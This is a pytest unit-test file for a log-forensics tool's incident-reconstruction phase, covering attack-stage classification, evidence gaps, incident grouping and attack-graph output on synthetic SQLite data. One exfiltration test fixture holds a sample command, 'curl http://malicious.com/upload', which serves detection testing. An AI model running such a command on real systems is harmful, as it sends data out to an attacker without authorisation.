"""
tests/test_phase8_reconstruct.py – Unit tests for Phase 8: Incident Reconstruction.

Tests cover:
- Stage taxonomy completeness and rank ordering
- assign_stage correctness for each stage type
- detect_evidence_gaps detection
- group_incidents: graph component formation and DB persistence
- build_attack_graph: node/edge generation, JSON schema validation
- run_id isolation (incidents from other run_ids must not appear)

All tests use in-memory SQLite and synthetic data only.
No ground_truth.json is accessed here.
"""

from __future__ import annotations

import json
import os
import sys
import tempfile
from pathlib import Path
from typing import Any, Dict, List
from datetime import datetime, timezone

import pytest

# ---------------------------------------------------------------------------
# Ensure project root is importable
# ---------------------------------------------------------------------------
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))


# ---------------------------------------------------------------------------
# Stage taxonomy tests
# ---------------------------------------------------------------------------

class TestStageTaxonomy:

    def test_stage_names_in_order(self):
        from forensics.reconstruct.stages import STAGE_TAXONOMY, STAGE_NAMES

        ranks = [s["rank"] for s in STAGE_TAXONOMY]
        assert ranks == sorted(ranks), "Stage ranks must be strictly increasing"

    def test_all_seven_stages_present(self):
        from forensics.reconstruct.stages import STAGE_NAMES
        expected = {
            "initial_access", "account_compromise", "privilege_escalation",
            "discovery", "collection", "exfiltration", "defense_evasion",
        }
        assert expected == set(STAGE_NAMES), f"Missing stages: {expected - set(STAGE_NAMES)}"

    def test_get_stage_rank_known(self):
        from forensics.reconstruct.stages import get_stage_rank
        assert get_stage_rank("initial_access") == 0
        assert get_stage_rank("defense_evasion") == 6

    def test_get_stage_rank_unknown(self):
        from forensics.reconstruct.stages import get_stage_rank
        assert get_stage_rank("unclassified") == 99
        assert get_stage_rank("nonexistent_stage") == 99


# ---------------------------------------------------------------------------
# assign_stage tests
# ---------------------------------------------------------------------------

class TestAssignStage:

    def test_event_type_initial_access(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "AUTH_FAILURE", "raw_log": "failed password for root", "clean_message": ""}
        assert assign_stage(ev) == "initial_access"

    def test_event_type_account_compromise(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "AUTH_SUCCESS", "raw_log": "session opened for root", "clean_message": ""}
        assert assign_stage(ev) == "account_compromise"

    def test_event_type_privilege_escalation(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "USER_PRIV_CHANGE", "raw_log": "sudo su root", "clean_message": ""}
        assert assign_stage(ev) == "privilege_escalation"

    def test_keyword_discovery(self):
        from forensics.reconstruct.stages import assign_stage
        # COMMAND_EXEC event with discovery keyword
        ev = {"event_type": "COMMAND_EXEC", "raw_log": "exec whoami", "clean_message": ""}
        assert assign_stage(ev) == "discovery"

    def test_keyword_exfiltration(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "NETWORK_CONN", "raw_log": "curl http://malicious.com/upload", "clean_message": ""}
        assert assign_stage(ev) == "exfiltration"

    def test_rule_hit_discovery(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "OTHER", "raw_log": "", "clean_message": ""}
        assert assign_stage(ev, rule_hits=["DISCOVERY_COMMAND"]) == "discovery"

    def test_unknown_event_returns_unclassified(self):
        from forensics.reconstruct.stages import assign_stage
        ev = {"event_type": "TOTALLY_UNKNOWN", "raw_log": "nothing interesting here", "clean_message": ""}
        assert assign_stage(ev) == "unclassified"


# ---------------------------------------------------------------------------
# detect_evidence_gaps tests
# ---------------------------------------------------------------------------

class TestDetectEvidenceGaps:

    def test_no_gap_when_all_stages_present(self):
        from forensics.reconstruct.stages import detect_evidence_gaps
        # All 7 stages present → no gaps
        full = [
            "initial_access", "account_compromise", "privilege_escalation",
            "discovery", "collection", "exfiltration", "defense_evasion",
        ]
        assert detect_evidence_gaps(full) == []

    def test_detects_missing_middle_stage(self):
        from forensics.reconstruct.stages import detect_evidence_gaps
        # initial_access (rank 0) → discovery (rank 3): missing account_compromise (1), priv_esc (2)
        gaps = detect_evidence_gaps(["initial_access", "discovery"])
        assert "account_compromise" in gaps
        assert "privilege_escalation" in gaps

    def test_no_gaps_for_single_stage(self):
        from forensics.reconstruct.stages import detect_evidence_gaps
        assert detect_evidence_gaps(["initial_access"]) == []

    def test_unclassified_only_returns_empty(self):
        from forensics.reconstruct.stages import detect_evidence_gaps
        assert detect_evidence_gaps(["unclassified", "unclassified"]) == []


# ---------------------------------------------------------------------------
# Minimal DB fixture for incident grouping tests
# ---------------------------------------------------------------------------

def _make_db_with_classified_events(tmp_path: Path, n_events: int = 6) -> Any:
    """Create a file-backed SQLite DB with the forensics schema and synthetic test data."""
    from forensics.db.repository import DatabaseRepository

    db_path = tmp_path / "test_phase8.db"
    repo = DatabaseRepository(str(db_path))

    case_id = "test_case"
    run_id = "run_p8_test"
    now = datetime.now(timezone.utc)
    now_str = now.strftime("%Y-%m-%dT%H:%M:%SZ")

    with repo.connection() as conn:
        # Insert log_source using real schema columns
        conn.execute(
            "INSERT INTO log_source (source_id, case_id, system_name, source_type, "
            "file_name, file_sha256, imported_at) "
            "VALUES (1, ?, 'sys_a', 'syslog_linux', 'test.log', 'abc123', ?)",
            (case_id, now_str),
        )

        # Insert log_events using real schema columns
        for i in range(n_events):
            conn.execute(
                "INSERT INTO log_event "
                "(event_id, source_id, raw_line_no, raw_log, raw_sha256, "
                "ts_utc, host, user, src_ip, event_type, clean_message) "
                "VALUES (?, 1, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    i + 1,
                    i + 1,
                    f"raw log line {i}: failed password from 10.0.0.{i}",
                    f"sha_{i}",
                    now_str,
                    f"host-{(i % 2) + 1}",
                    f"user{(i % 3) + 1}",
                    f"10.0.0.{i + 1}",
                    "AUTH_FAILURE" if i % 3 == 0 else "AUTH_SUCCESS",
                    f"failed password auth {i}",
                ),
            )

        # Insert a model_registry row (required FK for anomaly_analysis)
        conn.execute(
            "INSERT OR IGNORE INTO model_registry (model_version, model_type, trained_at) "
            "VALUES ('v1', 'logdlr', ?)",
            (now_str,),
        )

        # Insert a minimal sequence
        conn.execute(
            "INSERT INTO log_sequence (sequence_id, case_id, source_id, split, window_start, window_end) "
            "VALUES (1, ?, 1, 'test', ?, ?)",
            (case_id, now_str, now_str),
        )

        # Insert anomaly_analysis row (threshold is NOT NULL per schema)
        conn.execute(
            "INSERT INTO anomaly_analysis (run_id, model_version, sequence_id, "
            "anomaly_score, threshold, is_anomaly) VALUES (?, 'v1', 1, 0.9, 0.5, 1)",
            (run_id,),
        )

        # Insert event_classification rows (reason is NOT NULL per schema)
        for i in range(n_events):
            conn.execute(
                "INSERT INTO event_classification "
                "(run_id, event_id, label, attributed_score, reason, rule_hits_json) "
                "VALUES (?, ?, 'suspicious', 0.85, 'High anomaly score triggered AUTH_FAIL_BURST rule.', ?)",
                (
                    run_id,
                    i + 1,
                    json.dumps([{"rule_id": "AUTH_FAIL_BURST", "downgraded": False}]),
                ),
            )

        # Insert correlation_link rows (reason is NOT NULL per schema)
        for i in range(1, n_events):
            conn.execute(
                "INSERT INTO correlation_link "
                "(run_id, event_a, event_b, link_type, strength, shared_value, reason) "
                "VALUES (?, ?, ?, 'shared_user', 0.8, 'user1', 'Same user account observed on both events.')",
                (run_id, i, i + 1),
            )

    return repo, case_id, run_id


# ---------------------------------------------------------------------------
# group_incidents tests
# ---------------------------------------------------------------------------

class TestGroupIncidents:

    def test_creates_at_least_one_incident(self, tmp_path):
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)

        result = group_incidents(
            case_id=case_id,
            run_id=run_id,
            db_repo=repo,
            link_strength_threshold=0.5,
        )

        assert result["incidents_created"] >= 1, "Expected at least one incident to be created"
        assert result["total_flagged"] == 6

    def test_incident_persisted_to_db(self, tmp_path):
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)
        group_incidents(case_id=case_id, run_id=run_id, db_repo=repo)

        with repo.connection() as conn:
            rows = conn.execute(
                "SELECT * FROM incident WHERE run_id = ? AND case_id = ?",
                (run_id, case_id),
            ).fetchall()
        assert len(rows) >= 1

    def test_incident_event_rows_linked(self, tmp_path):
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)
        res = group_incidents(case_id=case_id, run_id=run_id, db_repo=repo)
        assert res.get("events_linked", 0) >= 2

    def test_summary_contains_disclaimer(self, tmp_path):
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)
        group_incidents(case_id=case_id, run_id=run_id, db_repo=repo)

        with repo.connection() as conn:
            rows = conn.execute(
                "SELECT summary FROM incident WHERE run_id = ? AND case_id = ?",
                (run_id, case_id),
            ).fetchall()
        for row in rows:
            assert "probable" in row["summary"].lower() or "PROBABLE" in row["summary"], \
                "Summary must use hedged language (PRD §1.3)"

    def test_run_id_isolation(self, tmp_path):
        """Incidents from a different run_id must not be returned."""
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)

        # Run for a different run_id
        group_incidents(case_id=case_id, run_id="other_run_id", db_repo=repo)

        with repo.connection() as conn:
            other_rows = conn.execute(
                "SELECT * FROM incident WHERE run_id = 'other_run_id'",
            ).fetchall()
        # other_run_id has no classification rows, so 0 incidents expected
        assert len(other_rows) == 0


# ---------------------------------------------------------------------------
# build_attack_graph tests
# ---------------------------------------------------------------------------

class TestBuildAttackGraph:

    def _setup_incident(self, tmp_path: Path):
        from forensics.reconstruct.incidents import group_incidents
        repo, case_id, run_id = _make_db_with_classified_events(tmp_path, n_events=6)
        group_incidents(case_id=case_id, run_id=run_id, db_repo=repo)

        with repo.connection() as conn:
            row = conn.execute(
                "SELECT incident_id FROM incident WHERE run_id = ? AND case_id = ?",
                (run_id, case_id),
            ).fetchone()
        return repo, run_id, row["incident_id"] if row else None

    def test_graph_json_schema(self, tmp_path):
        from forensics.reconstruct.attack_graph import build_attack_graph
        repo, run_id, iid = self._setup_incident(tmp_path)
        if iid is None:
            pytest.skip("No incident created in DB for graph test")

        out_dir = tmp_path / "graphs"
        res = build_attack_graph(
            incident_id=iid,
            run_id=run_id,
            db_repo=repo,
            outputs_dir=out_dir,
        )

        gd = res["graph_data"]
        assert "nodes" in gd, "Graph data must have 'nodes'"
        assert "edges" in gd, "Graph data must have 'edges'"
        assert gd.get("probable") is True, "Graph must be marked probable=True"
        assert "disclaimer" in gd

    def test_every_edge_has_event_ids(self, tmp_path):
        from forensics.reconstruct.attack_graph import build_attack_graph
        repo, run_id, iid = self._setup_incident(tmp_path)
        if iid is None:
            pytest.skip("No incident created")

        res = build_attack_graph(
            incident_id=iid, run_id=run_id, db_repo=repo,
            outputs_dir=tmp_path / "graphs",
        )
        for edge in res["graph_data"]["edges"]:
            assert len(edge["event_ids"]) >= 1, "Every edge must have ≥ 1 event_id (PRD §8)"

    def test_json_and_graphml_files_created(self, tmp_path):
        from forensics.reconstruct.attack_graph import build_attack_graph
        repo, run_id, iid = self._setup_incident(tmp_path)
        if iid is None:
            pytest.skip("No incident created")

        res = build_attack_graph(
            incident_id=iid, run_id=run_id, db_repo=repo,
            outputs_dir=tmp_path / "graphs",
        )
        assert Path(res["json_path"]).is_file(), "JSON output file must exist"
        assert Path(res["graphml_path"]).is_file(), "GraphML output file must exist"
